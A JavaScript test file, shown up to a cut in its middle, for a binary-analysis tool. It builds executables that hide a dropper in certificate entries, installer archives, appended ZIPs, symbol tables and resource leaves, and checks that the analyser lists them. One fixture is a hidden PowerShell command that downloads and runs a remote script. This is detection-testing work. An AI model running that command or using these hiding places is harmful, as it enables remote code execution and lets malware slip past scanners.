'use strict';
// ════════════════════════════════════════════════════════════════════════════
// exe-contents-bytes.test.js — what a program carries is listed to the
// line src/exe-contents.js keeps (a label that keeps bytes out of the
// listing is earned by reading them; header fields count only as far as
// a loader takes them), against files built to hide bytes from it:
//
//   • a Certificate Table whose entries are no signature (SignedData
//     shells Loupe's Authenticode reader reads no certificate from, X509
//     entries), a signature with data stuffed after its structure, a
//     second entry; a signed program that gains nothing for it;
//   • readers' headers that describe more than the reader read (a bare
//     PyInstaller trailer, a .NET bundle manifest, py2exe's resource);
//   • bytes between the entries of an appended ZIP, and between its
//     directory and its end record (Zip64 too);
//   • a "COFF symbol table" that is a payload;
//   • universal Mach-O entries that are no slice;
//   • the readers' files pushed past the scan's limit by resource blobs;
//   • overlapping resource leaves (prefixes of one region, the file's
//     own head);
//   • a resource directory where the loader finds it, not where a naive
//     mapping does;
//   • bytes inside the image no section, segment or table covers; a DOS
//     stub over 1 KiB; a bound import table and SizeOfHeaders that claim
//     more than the header region; the program itself as a resource
//     holding the resources inside it;
//   • scripts in resources, and four bytes that pass for a structure;
//   • a payload at the head of an overlay too large to analyse;
//   • names that clean to one path, names that would pick an analyser,
//     a directory of exactly 512 leaves.
// Every input is built here.
// ════════════════════════════════════════════════════════════════════════════

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');
const { loadModules } = require('../helpers/load-bundle.js');
const P = require('../helpers/pe-builder.js');
const B = require('../helpers/python-builder.js');

const REPO = path.resolve(__dirname, '..', '..');
const ctx = loadModules([
  'src/constants.js', 'src/hashes.js', 'src/mitre.js', 'src/trusted-cas.js', 'src/binary-reader.js',
  'src/renderer-helpers.js', 'src/binary-class.js', 'src/capabilities.js', 'src/binary-overlay.js',
  'src/binary-strings.js', 'src/binary-exports.js', 'src/renderers/x509-renderer.js', 'src/util/bytes.js',
  'src/inner-files.js', 'src/file-format.js', 'src/renderer-registry.js', 'src/renderers/go-binary.js',
  'vendor/pako.min.js', 'src/decompressor.js', 'src/util/cipher.js', 'src/renderers/python-marshal.js', 'src/renderers/python-packed.js',
  'src/renderers/autoit-script.js', 'src/renderers/dotnet-metadata.js', 'src/renderers/dotnet-resources.js', 'src/renderers/dotnet-assembly.js',
  'src/exe-wrappers.js', 'src/exe-contents.js', 'src/renderers/pe-renderer.js', 'src/renderers/elf-renderer.js', 'src/renderers/macho-renderer.js',
  'src/zip-recover.js', 'src/render-route.js', 'src/verdict.js',
], { expose: ['PeRenderer', 'ElfRenderer', 'MachoRenderer', 'ExeContents', 'PARSER_LIMITS', 'InnerFiles', 'RenderRoute', 'Verdict'] });
const { PeRenderer, ElfRenderer, MachoRenderer, ExeContents, PARSER_LIMITS: L, RenderRoute, Verdict } = ctx;

const plain = (x) => JSON.parse(JSON.stringify(x === undefined ? null : x));
const read = (rel) => fs.readFileSync(path.join(REPO, rel));
const ab = (b) => b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength);
const rnd = (n, seed) => {
  const out = Buffer.alloc(n);
  for (let i = 0, k = 0; i < n; k++) {
    const h = crypto.createHash('sha256').update('b:' + (seed || 0) + ':' + k).digest();
    h.copy(out, i);
    i += h.length;
  }
  return out;
};
// A program that carries a program (it rates on its own): the payload
// each hiding place is tried with.
const PAYLOAD = read('examples/pe/rcdata-dropper.exe');
const MANIFEST = { rsrc: P.resources([{ type: 24, names: [{ name: 1, langs: [{ lang: 0, data: Buffer.from('<assembly/>') }] }] }]) };

function analyse(bytes, opts) {
  const t0 = Date.now();
  const f = new PeRenderer().analyzeForSecurity(ab(bytes), 'x.exe', opts);
  f._ms = Date.now() - t0;
  return f;
}
const members = (f, source) => (f._innerFiles || []).filter(e => !source || e.source === source);
const said = (f) => f.exeInfo.contents.notListed.map(x => x.what + ' | ' + x.why).join('\n');
const isPE = (e) => { const d = e.read(); return d && d[0] === 0x4D && d[1] === 0x5A; };
// Where the Certificate Table's entry is in the optional header of a
// pe-builder program.
const CERT_DD = 0x40 + 24 + 96 + 32;

// ── 1. The Certificate Table ─────────────────────────────────────────────

test('a WIN_CERTIFICATE header in front of a program is no signature: the program is listed', () => {
  for (const [rev, type] of [[0x0200, 2], [0x0100, 1]]) {
    const head = Buffer.alloc(8);
    head.writeUInt32LE(8 + PAYLOAD.length, 0);
    head.writeUInt16LE(rev, 4);
    head.writeUInt16LE(type, 6);
    const built = P.pe(Object.assign({}, MANIFEST, { cert: Buffer.concat([head, PAYLOAD]) }));
    const f = analyse(built.bytes);
    const ov = members(f, 'overlay');
    assert.equal(ov.length, 1, 'rev ' + rev);
    // The entry's header is cut off: the program is listed from its own
    // first byte, so it is analysed as the program it is.
    assert.equal(ov[0].size, PAYLOAD.length);
    assert.equal(ov[0].offset, built.overlayAt + 8);
    assert.ok(isPE(ov[0]));
    assert.match(f.exeInfo.contents.listed[0].what, /inside a certificate entry no signature was read from/);
    assert.doesNotMatch(said(f), /Authenticode signature/);
    assert.match(said(f), /the header of a certificate entry no signature was read from/);
  }
});

test('data stuffed into a signature\'s entry after its structure is a file, and a row of its own', () => {
  const sd = P.realSignature();
  const entry = Buffer.concat([sd, PAYLOAD]);
  const cert = P.winCert(entry);
  const built = P.pe(Object.assign({}, MANIFEST, { cert }));
  const f = analyse(built.bytes);
  const ov = members(f, 'overlay');
  assert.equal(ov.length, 1);
  assert.equal(ov[0].offset, built.overlayAt + 8 + sd.length);
  assert.ok(isPE(ov[0]));
  assert.match(f.exeInfo.contents.listed[0].what, /after the Authenticode signature, inside its certificate entry/);
  assert.match(said(f), /the Authenticode signature \| part of the program/);
  const row = f.externalRefs.find(r => /inside the Authenticode certificate table after the signature/.test(r.value || r.url || ''));
  assert.ok(row);
  assert.equal(row.severity, 'medium');
  assert.equal(Verdict.tierOf ? Verdict.tierOf(f) !== 'low' : f.risk !== 'low', true);
  // Zeros there are padding: nothing listed, no row.
  const g = analyse(P.pe(Object.assign({}, MANIFEST, { cert: P.winCert(Buffer.concat([sd, Buffer.alloc(64)])) })).bytes);
  assert.equal(members(g, 'overlay').length, 0);
  assert.ok(!g.externalRefs.some(r => /certificate table after the signature/.test(r.value || '')));
});

test('a second entry after a real signature, and an entry whose DER length lies, are listed', () => {
  const head = Buffer.alloc(8);
  head.writeUInt32LE(8 + PAYLOAD.length, 0);
  head.writeUInt16LE(0x0200, 4);
  head.writeUInt16LE(2, 6);
  const real = P.winCert(P.realSignature());
  const f = analyse(P.pe(Object.assign({}, MANIFEST, { cert: Buffer.concat([real, head, PAYLOAD]) })).bytes);
  const ov = members(f, 'overlay');
  assert.equal(ov.length, 1);
  assert.equal(ov[0].size, PAYLOAD.length);
  assert.ok(isPE(ov[0]));
  assert.match(said(f), /the Authenticode signature/);
  // A SEQUENCE whose length runs past its entry: not a signature.
  const sd = P.realSignature();
  sd[2] = 0xFF;
  const g = analyse(P.pe(Object.assign({}, MANIFEST, { cert: P.winCert(sd) })).bytes);
  assert.equal(members(g, 'overlay').length, 1);
  assert.doesNotMatch(said(g), /Authenticode signature/);
});

// A signature is what Loupe's own Authenticode reader reads: the first
// entry, PKCS_SIGNED_DATA, its certificates read (`pe.certificates`). A
// shell that only looks like one is listed, with the program inside it.
test('a certificate entry no signature is read from is listed whole: SignedData shells, X509 entries, a second entry', () => {
  const OID = Buffer.from([0x06, 0x09, 0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x07, 0x02]);
  const winCert = (body, type) => { const b = P.winCert(body); b.writeUInt16LE(type || 2, 6); return b; };
  const shells = {
    // SignedData's OID, then an [0] whose content is the program.
    'OID + [0] { OCTET STRING program }': winCert(P.der(0x30, Buffer.concat([OID, P.der(0xA0, P.der(0x04, PAYLOAD))]))),
    // The OID, then the program's raw bytes inside the SEQUENCE.
    'OID then raw bytes': winCert(P.der(0x30, Buffer.concat([OID, PAYLOAD]))),
    // An X509 entry (type 1): a SEQUENCE around the program.
    'type 1 SEQUENCE': winCert(P.der(0x30, PAYLOAD), 1),
    // A real signature, then a second entry, type 1, around the program.
    'second entry, type 1': Buffer.concat([P.winCert(P.realSignature()), winCert(P.der(0x30, PAYLOAD), 1)]),
  };
  for (const [what, cert] of Object.entries(shells)) {
    const f = analyse(P.pe(Object.assign({}, MANIFEST, { cert })).bytes);
    const ov = members(f, 'overlay');
    assert.equal(ov.length, 1, what);
    const d = Buffer.from(ov[0].read());
    // The program is inside what is listed; nothing of it is called the signature.
    assert.ok(d.indexOf(PAYLOAD.subarray(0, 4096)) >= 0, what);
    assert.match(f.exeInfo.contents.listed[0].what, /inside a certificate entry no signature was read from/, what);
    if (what === 'second entry, type 1') {
      assert.ok(f.peInfo.certificates.length > 0);
      assert.match(said(f), /the Authenticode signature \| part of the program/, what);
      assert.equal(ov[0].offset + ov[0].size, f.peInfo.dataDirectories[4].rva + f.peInfo.dataDirectories[4].size);
    } else {
      assert.equal(f.peInfo.certificates.length, 0, what);
      assert.doesNotMatch(said(f), /the Authenticode signature/, what);
    }
  }
});

test('a signed program gains no member and no row for its signature', () => {
  const plainPe = analyse(P.pe(MANIFEST).bytes);
  const signed = analyse(P.pe(Object.assign({}, MANIFEST, { cert: P.winCert(P.realSignature()) })).bytes);
  assert.ok(signed.peInfo.certificates.length > 0);
  assert.equal(members(signed).length, 0);
  assert.match(said(signed), /^the Authenticode signature \| part of the program, not a file$/m);
  assert.ok(!signed.externalRefs.some(r => /Authenticode certificate table/.test(r.value || '')));
  assert.equal(members(plainPe).length, 0);
  // The fixture signed for real lists nothing either.
  const dll = analyse(read('examples/pe/signed-example.dll'));
  assert.ok(dll.peInfo.certificates.length > 0);
  assert.ok(!members(dll, 'overlay').length, plain(dll.exeInfo.contents.listed));
});

// ── 2. Readers claim what they read ──────────────────────────────────────

test('a bare PyInstaller trailer whose length covers the file claims only itself', () => {
  const built = P.pe({ rsrc: P.resources([{ type: 10, names: [{ name: 7, langs: [{ lang: 0, data: PAYLOAD }] }] }]), overlay: PAYLOAD });
  const cookie = Buffer.alloc(24);
  Buffer.from('4d45490c0b0a0b0e', 'hex').copy(cookie, 0);
  cookie.writeUInt32BE(built.bytes.length + 24, 8);
  cookie.writeUInt32BE(0, 12);
  cookie.writeInt32BE(0, 16);
  cookie.writeInt32BE(311, 20);
  const f = analyse(Buffer.concat([built.bytes, cookie]));
  assert.equal(f.pythonInfo && f.pythonInfo.packer, 'PyInstaller');
  assert.ok(members(f, 'resource').some(isPE), 'the RCDATA program is listed');
  const ov = members(f, 'overlay');
  assert.equal(ov.length, 1);
  assert.equal(ov[0].size, PAYLOAD.length);
  assert.match(said(f), /the PyInstaller archive \| read by the Python program reader/);
  const row = f.exeInfo.contents.notListed.find(x => /PyInstaller archive/.test(x.what));
  assert.equal(row.size, 24);
});

test('a PyInstaller archive with bytes between its entries: the bytes between are listed', () => {
  // Three stretches of data; the table lists the middle one as empty.
  const arc = Buffer.from(B.carchive([
    { name: 'a.txt', type: 'x', data: B.utf8('hello there, a bundled file') },
    { name: 'p', type: 'x', data: PAYLOAD, lie: { stored: 0, size: 0 } },
    { name: 'b.txt', type: 'x', data: B.utf8('and another one') },
  ]));
  const f = analyse(P.pe(Object.assign({}, MANIFEST, { overlay: arc })).bytes);
  assert.equal(f.pythonInfo.packer, 'PyInstaller');
  const ov = members(f, 'overlay');
  assert.equal(ov.length, 1, plain(ov.map(e => e.path)).join());
  assert.equal(ov[0].size, PAYLOAD.length);
  assert.ok(isPE(ov[0]));
});

// A .NET single-file bundle: the marker (header offset, then the 32-byte
// signature) and a manifest of `files` ({ path, data }) after `lead`.
function bundle(lead, files, opts) {
  const SIG = Buffer.from('8b1202b96a612038727b930214d7a03213f5b9e6efae3318ee3b2dce24b36aae', 'hex');
  const str7 = (s) => Buffer.concat([Buffer.from([Buffer.byteLength(s)]), Buffer.from(s)]);
  const marker = Buffer.alloc(40);
  SIG.copy(marker, 8);
  const datas = [];
  let at = lead.length + marker.length;
  const entries = [];
  for (const f of files) {
    datas.push(f.data);
    const e = Buffer.alloc(17);
    e.writeUInt32LE(f.at !== undefined ? f.at : at, 0);
    e.writeUInt32LE(f.data.length, 8);
    e[16] = 1;
    entries.push(Buffer.concat([e, str7(f.path)]));
    at += f.data.length;
  }
  const headerOffset = at + ((opts && opts.gap) ? opts.gap.length : 0);
  marker.writeUInt32LE(headerOffset, 0);
  const head = Buffer.alloc(12);
  head.writeUInt32LE(1, 0);
  head.writeInt32LE(files.length, 8);
  return Buffer.concat([lead, marker, ...datas, (opts && opts.gap) || Buffer.alloc(0), head, str7('bundle-id'), ...entries]);
}

test('a .NET bundle manifest claims its files and itself, not what lies between', () => {
  // One empty file at offset 0, the payload in front of the manifest.
  const built = P.pe(MANIFEST);
  const ov = bundle(Buffer.alloc(0), [{ path: 'a', data: Buffer.alloc(0), at: 0 }], { gap: PAYLOAD });
  const bytes = Buffer.concat([built.bytes, ov]);
  // The marker's header offset is relative to the whole file.
  const markerAt = built.bytes.length;
  bytes.writeUInt32LE(built.bytes.length + 40 + PAYLOAD.length, markerAt);
  const f = analyse(bytes);
  assert.ok(f.peInfo.dotnetHost && f.peInfo.dotnetHost.bundle, 'read as a bundle');
  const o = members(f, 'overlay').filter(isPE);
  assert.equal(o.length, 1);
  assert.equal(o[0].offset, built.bytes.length + 40);
  assert.match(said(f), /the \.NET single-file bundle \(2 stretches\) \| read by the \.NET reader/);
});

test('py2exe: the code it read is claimed; the rest of the resource and a second one are listed', () => {
  const code = B.marshal({ list: [B.code({ name: '<module>', filename: 'boot_common.py' }), B.code({ name: '<module>', filename: 'tool.py' })] }, 'py311');
  const script = Buffer.from(B.py2exeScript(code, ''));
  // py2exeScript ends with two NULs after the code: drop them, then the payload.
  const res = Buffer.concat([script.subarray(0, script.length - 2), PAYLOAD]);
  const f = analyse(P.pe({ rsrc: P.resources([
    { type: 'PYTHONSCRIPT', names: [{ name: 1, langs: [{ lang: 0, data: res }] }, { name: 2, langs: [{ lang: 0, data: PAYLOAD }] }] },
    { type: 'PYTHON312.DLL', names: [{ name: 1, langs: [{ lang: 0, data: Buffer.alloc(32) }] }] },
  ]) }).bytes);
  assert.equal(f.pythonInfo.packer, 'py2exe');
  const r = members(f, 'resource');
  assert.ok(r.some(e => /PYTHONSCRIPT\/1 \(from byte/.test(e.path) && isPE(e)), plain(r.map(e => e.path)).join());
  assert.ok(r.some(e => e.path === '[resource] PYTHONSCRIPT/2' && isPE(e)));
  assert.match(said(f), /resource PYTHONSCRIPT\/1 \| read by the Python program reader as the py2exe script resource/);
});

// ── 3. An appended ZIP ───────────────────────────────────────────────────

// A stored ZIP of `files` ({ name, data }), with `between` written after
// the first entry's data and before the next header.
function zip(files, between) {
  const locals = [], cds = [];
  let off = 0;
  files.forEach((f, i) => {
    const name = Buffer.from(f.name);
    const crc = zlibCrc(f.data);
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(f.data.length, 18); lh.writeUInt32LE(f.data.length, 22); lh.writeUInt16LE(name.length, 26);
    const cd = Buffer.alloc(46);
    cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6); cd.writeUInt32LE(crc, 16);
    cd.writeUInt32LE(f.data.length, 20); cd.writeUInt32LE(f.data.length, 24); cd.writeUInt16LE(name.length, 28); cd.writeUInt32LE(off, 42);
    const part = [lh, name, f.data];
    if (i === 0 && between) part.push(between);
    const blob = Buffer.concat(part);
    locals.push(blob);
    cds.push(Buffer.concat([cd, name]));
    off += blob.length;
  });
  const cd = Buffer.concat(cds);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(files.length, 8); eocd.writeUInt16LE(files.length, 10);
  eocd.writeUInt32LE(cd.length, 12); eocd.writeUInt32LE(off, 16);
  return Buffer.concat([...locals, cd, eocd]);
}
function zlibCrc(b) { return require('node:zlib').crc32 ? require('node:zlib').crc32(b) : 0; }

test('an appended ZIP claims its entries and directory; a program between entries is listed', () => {
  const z = zip([{ name: 'readme.txt', data: Buffer.from('read me first, please') }, { name: 'b.txt', data: Buffer.from('second file') }], PAYLOAD);
  const built = P.pe(Object.assign({}, MANIFEST, { overlay: z }));
  const r = RenderRoute._readZip({}, ab(built.bytes), { id: 'pe', via: 'magic' });
  assert.ok(r && r.claims && r.claims.length >= 2, 'the ZIP is read and its spans claimed');
  // Any ZIP tool opens the file as this archive: it is rated as one,
  // names and all, unless a reader read the program as its unpacker.
  assert.equal(r.appended, r.members[0]);
  assert.ok(!r.members[0].carried);
  const f = analyse(built.bytes, { claims: r.claims });
  const ov = members(f, 'overlay');
  assert.equal(ov.length, 1);
  assert.equal(ov[0].size, PAYLOAD.length);
  assert.ok(isPE(ov[0]));
  // The archive is a file inside, listed and counted as one (the load
  // lists it), not bytes nobody listed.
  assert.doesNotMatch(said(f), /read by ZIP readers/);
  const zr = f.exeInfo.contents.listed.find(x => x.source === 'zip');
  assert.ok(zr, 'the archive is in the listing');
  assert.equal(zr.path, '[ZIP archive at byte ' + built.overlayAt + ']');
  assert.equal(f.exeInfo.contents.counts.zip, 1);
  assert.equal(f.exeInfo.contents.total, ov.length + 1);
  // By kind: the program between the entries before the archive.
  RenderRoute._applyZip(f, r);
  assert.deepEqual(plain(f._innerFiles.map(e => e.path)), [ov[0].path, '[ZIP archive at byte ' + built.overlayAt + ']']);
  assert.ok(!f._innerFiles[1].carried);
  // A py2exe script resource alone does not make the archive the
  // program's own: nothing ties it to the archive.
  const py2exe = (imports) => ({ packer: 'py2exe', script: { offset: 1, size: 1 }, zipPath: '', python: '3.7', scripts: [{ name: 'main', own: true, imports }] });
  const r3 = RenderRoute._readZip({}, ab(built.bytes), { id: 'pe', via: 'magic' });
  RenderRoute._applyZip(Object.assign(analyse(built.bytes, { claims: r3.claims }), { pythonInfo: py2exe(['readme']) }), r3);
  assert.ok(!r3.members[0].carried);
  // Its modules are: the module its script imports, as compiled code of
  // the Python it was read as. A name alone, or another version, is not.
  const mod = B.pyc('3.7', B.marshal(B.code({ name: '<module>', filename: 'app.py' }), 'py38'));
  const lib = (name, data) => {
    const z = zip([{ name, data: Buffer.from(data) }]);
    const b = P.pe(Object.assign({}, MANIFEST, { overlay: z })).bytes;
    const rr = RenderRoute._readZip({}, ab(b), { id: 'pe', via: 'magic' });
    RenderRoute._applyZip(Object.assign(analyse(b, { claims: rr.claims }), { pythonInfo: py2exe(['os.path', 'app']) }), rr);
    return rr.members[0].carried === true;
  };
  assert.equal(lib('app/__init__.pyc', mod), true);
  assert.equal(lib('app.pyc', mod), true);
  assert.equal(lib('other.pyc', mod), false);
  assert.equal(lib('app.pyc', Buffer.from('not compiled code, just text that names a module')), false);
  assert.equal(lib('app.pyc', B.pyc('3.12', B.marshal(B.code({ name: '<module>' }), 'py311'))), false);
  // Without anything between: nothing listed.
  const z2 = zip([{ name: 'readme.txt', data: Buffer.from('read me first, please') }]);
  const b2 = P.pe(Object.assign({}, MANIFEST, { overlay: z2 })).bytes;
  const r2 = RenderRoute._readZip({}, ab(b2), { id: 'pe', via: 'magic' });
  assert.equal(members(analyse(b2, { claims: r2.claims }), 'overlay').length, 0);
});

// ── 4. The COFF symbol table ─────────────────────────────────────────────

test('a payload passed off as a COFF symbol table is listed', () => {
  // One symbol, and a string table whose length covers the payload.
  const sym = Buffer.alloc(18);
  sym.write('main', 0, 'latin1');
  sym[16] = 2;
  const strs = Buffer.alloc(4);
  strs.writeUInt32LE(4 + PAYLOAD.length, 0);
  let built = P.pe(Object.assign({}, MANIFEST, { overlay: Buffer.concat([sym, strs, PAYLOAD]) }));
  built.bytes.writeUInt32LE(built.overlayAt, 0x40 + 4 + 8);
  built.bytes.writeUInt32LE(1, 0x40 + 4 + 12);
  let f = analyse(built.bytes);
  // The record and the table's length read as a table; strings no symbol
  // names are not its: the payload is listed from its first byte.
  let ov = members(f, 'overlay');
  assert.equal(ov.length, 1);
  assert.equal(ov[0].offset, built.overlayAt + 18 + 4);
  assert.ok(isPE(ov[0]));
  // The count alone covering the payload.
  built = P.pe(Object.assign({}, MANIFEST, { overlay: Buffer.concat([PAYLOAD, Buffer.alloc(4)]) }));
  built.bytes.writeUInt32LE(built.overlayAt, 0x40 + 4 + 8);
  built.bytes.writeUInt32LE(Math.floor(PAYLOAD.length / 18), 0x40 + 4 + 12);
  f = analyse(built.bytes);
  assert.ok(members(f, 'overlay').some(isPE));
  assert.doesNotMatch(said(f), /COFF symbol table/);
  // A real-shaped table stays part of the program, whole.
  const real = P.pe({ symbols: { count: 3, strings: 'alpha\0beta\0' } });
  const peReal = new PeRenderer()._parse(new Uint8Array(ab(real.bytes)));
  const symAt = (b) => b.readUInt32LE(0x40 + 4 + 8);
  assert.deepEqual(plain(ExeContents.coffSymbols(real.bytes, peReal)), [[symAt(real.bytes), symAt(real.bytes) + 3 * 18 + 4 + 11]]);
  // A script passed off as a string no symbol names: listed as text.
  const script = 'powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString(\'http://198.51.100.7/a.ps1\')"\r\n'.repeat(3) + '\0';
  built = P.pe(Object.assign({}, MANIFEST, { symbols: { count: 1, strings: 'main\0' + script } }));
  f = analyse(built.bytes);
  ov = members(f, 'overlay');
  assert.equal(ov.length, 1);
  assert.equal(ov[0].offset, symAt(built.bytes) + 18 + 4 + 5);
  assert.match(Buffer.from(ov[0].read()).toString('latin1'), /^powershell -nop/);
  // A file name too long for its record is a string the table holds
  // (four zero bytes, then its offset, in the .file symbol's record).
  built = P.pe({ symbols: { count: 3, strings: 'main\0C:/build/a/rather/long/path/to/source.c\0' } });
  const at = symAt(built.bytes);
  built.bytes.fill(0, at + 18, at + 54);
  built.bytes.write('.file', at + 18, 'latin1');
  built.bytes[at + 18 + 16] = 103;
  built.bytes[at + 18 + 17] = 1;
  built.bytes.writeUInt32LE(4 + 5, at + 36 + 4);
  const r = ExeContents.coffSymbols(built.bytes, new PeRenderer()._parse(new Uint8Array(ab(built.bytes))));
  assert.deepEqual(plain(r), [[at, at + 3 * 18 + 4 + 5 + 'C:/build/a/rather/long/path/to/source.c'.length + 1]]);
  // A .file symbol with more auxiliary records than a path needs is no
  // symbol table.
  built.bytes[at + 18 + 17] = 17;
  assert.equal(ExeContents.coffSymbols(built.bytes, { coff: { symbolTable: at, symbolCount: 20, numSections: 1, optHeaderSize: 0xE0 } }), null);
});

// ── 5. Universal Mach-O ──────────────────────────────────────────────────

function fat(entries, size) {
  const b = Buffer.alloc(size);
  b.writeUInt32BE(0xCAFEBABE, 0);
  b.writeUInt32BE(entries.length, 4);
  entries.forEach(([cpu, off, len], i) => { b.writeUInt32BE(cpu, 8 + 20 * i); b.writeUInt32BE(off, 16 + 20 * i); b.writeUInt32BE(len, 20 + 20 * i); b.writeUInt32BE(12, 24 + 20 * i); });
  return b;
}

test('universal Mach-O: an entry that is no Mach-O, or covers the whole file, hides nothing', () => {
  const thin = read('examples/macos-system/overlay-random.dylib');
  const span = Math.ceil(thin.length / 0x1000) * 0x1000;
  // A PE listed as the ARM64 slice.
  const size = 0x1000 + span + Math.ceil(PAYLOAD.length / 0x1000) * 0x1000;
  let b = fat([[0x01000007, 0x1000, thin.length], [0x0100000C, 0x1000 + span, PAYLOAD.length]], size);
  thin.copy(b, 0x1000);
  b.writeUInt32LE(0x01000007, 0x1000 + 4);
  PAYLOAD.copy(b, 0x1000 + span);
  let f = new MachoRenderer().analyzeForSecurity(ab(b), 'u');
  assert.ok((f._innerFiles || []).some(e => e.offset === 0x1000 + span && isPE(e)), 'the PE is listed');
  assert.match(said(f), /the entry for the ARM64 \(AArch64\) slice \| its bytes are not a Mach-O for that CPU/);
  // An entry over the whole file, a PE in the gap between slices.
  const gapAt = 0x1000 + span;
  b = fat([[0x01000007, 0x1000, thin.length], [0x0100000C, 0, size]], size);
  thin.copy(b, 0x1000);
  b.writeUInt32LE(0x01000007, 0x1000 + 4);
  PAYLOAD.copy(b, gapAt);
  f = new MachoRenderer().analyzeForSecurity(ab(b), 'u');
  assert.ok((f._innerFiles || []).some(e => e.offset === gapAt && isPE(e)), 'the PE in the gap is listed');
  assert.match(said(f), /overlaps the universal header or another slice/);
});

// ── 6. The readers' files first ──────────────────────────────────────────

test('the readers\' files come before resource blobs (the scan reaches the bundle\'s program)', () => {
  const blobs = [];
  for (let i = 0; i < 400; i++) blobs.push({ name: 1000 + i, langs: [{ lang: 0, data: rnd(16 * 1024, 100 + i) }] });
  const built = P.pe({ rsrc: P.resources([{ type: 10, names: blobs.slice(0, 200) }, { type: 'BLOBS', names: blobs.slice(200) }]) });
  const ov = bundle(Buffer.alloc(0), [{ path: 'evil.dll', data: PAYLOAD }]);
  const bytes = Buffer.concat([built.bytes, ov]);
  bytes.writeUInt32LE(bytes.length - (ov.length - 40 - PAYLOAD.length), built.bytes.length);
  const f = analyse(bytes);
  assert.equal(f._innerFiles[0].source, 'dotnet');
  assert.match(f._innerFiles[0].path, /evil\.dll/);
  assert.equal(members(f, 'resource').length, 400);
  assert.ok(f._innerFiles.indexOf(members(f, 'resource')[0]) > 0);
});

// ── 7. Overlapping leaves ────────────────────────────────────────────────

test('nine views of one region are one file, charged once; the payload beside them is listed', () => {
  const MiB = 1024 * 1024;
  const decoy = Buffer.concat([PAYLOAD, rnd(3 * MiB, 7)]);
  const pay = Buffer.concat([PAYLOAD, Buffer.from('the real payload')]);
  const tree = [{ type: 10, names: [{ name: 'D0', langs: [{ lang: 0, data: decoy }] }, { name: 'PAY', langs: [{ lang: 0, data: pay }] }] }];
  for (let i = 1; i < 9; i++) tree[0].names.push({ name: 'D' + i, langs: [{ lang: 0, data: Buffer.alloc(0), at: 0 }] });
  const built = P.pe({ rsrcRaw: (rva) => {
    const b = P.resources(tree)(rva);
    const ents = entries(b);
    const d0 = b.readUInt32LE(ents[0]);
    for (let i = 2; i < ents.length; i++) { b.writeUInt32LE(d0, ents[i]); b.writeUInt32LE(decoy.length - (i - 1), ents[i] + 4); }
    return b;
  } });
  let charged = 0;
  const budget = { consume: (n, bytes) => { charged += bytes; return true; } };
  const pe = new PeRenderer()._parse(new Uint8Array(ab(built.bytes)));
  const f = { externalRefs: [], interestingStrings: [], metadata: {} };
  ExeContents.apply(f, new Uint8Array(ab(built.bytes)), { format: 'pe', pe, overlay: null, claims: [], budget });
  const r = members(f, 'resource');
  assert.deepEqual(plain(r.map(e => e.path).sort()), ['[resource] RCDATA/D0', '[resource] RCDATA/PAY']);
  assert.equal(f.exeInfo.contents.listed.find(x => /D0$/.test(x.path)).aliases, 8);
  assert.equal(charged, decoy.length + pay.length);
});

test('512 leaves over the program\'s own head: none is analysed, in bounded time', () => {
  // RVA 0 maps the headers; leaves that run past them into the sections
  // are no stretch of the file. Leaves inside the headers are the
  // program's head: one listed, not analysed.
  const names = [];
  for (let i = 0; i < 256; i++) names.push({ name: i + 1, langs: [{ lang: 0, data: Buffer.alloc(0), at: 0, rva: 0, size: 100000 - i }] });
  const small = [];
  for (let i = 0; i < 256; i++) small.push({ name: i + 1, langs: [{ lang: 0, data: Buffer.alloc(0), at: 0, rva: 0, size: 0x200 - i }] });
  const built = P.pe({ rsrc: P.resources([{ type: 10, names }, { type: 'X', names: small }]), overlay: rnd(100000, 9) });
  const f = analyse(built.bytes);
  const r = members(f, 'resource');
  assert.equal(r.length, 1);
  assert.equal(r[0].skip, 'depth');
  assert.equal(f.exeInfo.contents.listed[0].aliases, 255);
  assert.match(said(f), /256 resources whose data is not one stretch of the file/);
  assert.ok(f._ms < 5000, f._ms + ' ms');
});

// ── 8. The resource directory where the loader finds it ──────────────────

test('a .rsrc with virtual size 0, or a raw pointer the loader rounds down, is read', () => {
  const tree = [{ type: 10, names: [{ name: 1, langs: [{ lang: 0, data: PAYLOAD }] }] }];
  let built = P.pe({ rsrc: P.resources(tree) });
  built.bytes.writeUInt32LE(0, built.sectionHeaders + 40 + 8);
  let f = analyse(built.bytes);
  assert.ok(members(f, 'resource').some(isPE), 'virtual size 0');
  built = P.pe({ rsrc: P.resources(tree) });
  built.bytes.writeUInt32LE(built.rsrcOff + 0x1FF, built.sectionHeaders + 40 + 20);
  f = analyse(built.bytes);
  assert.ok(members(f, 'resource').some(isPE), 'raw pointer 0x5FF');
  // A directory in no section: said.
  built = P.pe({ rsrc: P.resources(tree) });
  built.bytes.writeUInt32LE(0x7000000, 0x40 + 24 + 96 + 16);
  f = analyse(built.bytes);
  assert.match(f.exeInfo.contents.limits.join(' '), /resource directory the header names \(RVA 0x7000000\) is in no bytes of the file the loader maps/);
  assert.ok(f.incomplete.some(x => /read only in part/.test(x.what) && /resource directory/.test(x.why)));
});

// ── 9. Bytes inside the image no structure covers ────────────────────────

test('a PE: a program between sections, or under a section grown past its virtual size, is listed', () => {
  const tree = [{ type: 24, names: [{ name: 1, langs: [{ lang: 0, data: Buffer.from('<assembly/>') }] }] }];
  let built = P.pe({ rsrc: P.resources(tree), gap: PAYLOAD });
  let f = analyse(built.bytes);
  let ov = members(f, 'overlay');
  assert.equal(ov.length, 1);
  assert.match(ov[0].path, /^\[unmapped at byte /);
  assert.ok(isPE(ov[0]));
  assert.match(f.exeInfo.contents.listed[0].what, /between sections/);
  // Zeros between sections: silent.
  f = analyse(P.pe({ rsrc: P.resources(tree), gap: Buffer.alloc(1024) }).bytes);
  assert.equal(members(f).length, 0);
  assert.doesNotMatch(said(f), /between sections|no structure covers/);
  // The last section's raw size grown over an appended program.
  built = P.pe({ rsrc: P.resources(tree), overlay: PAYLOAD });
  const sh = built.sectionHeaders + 40;
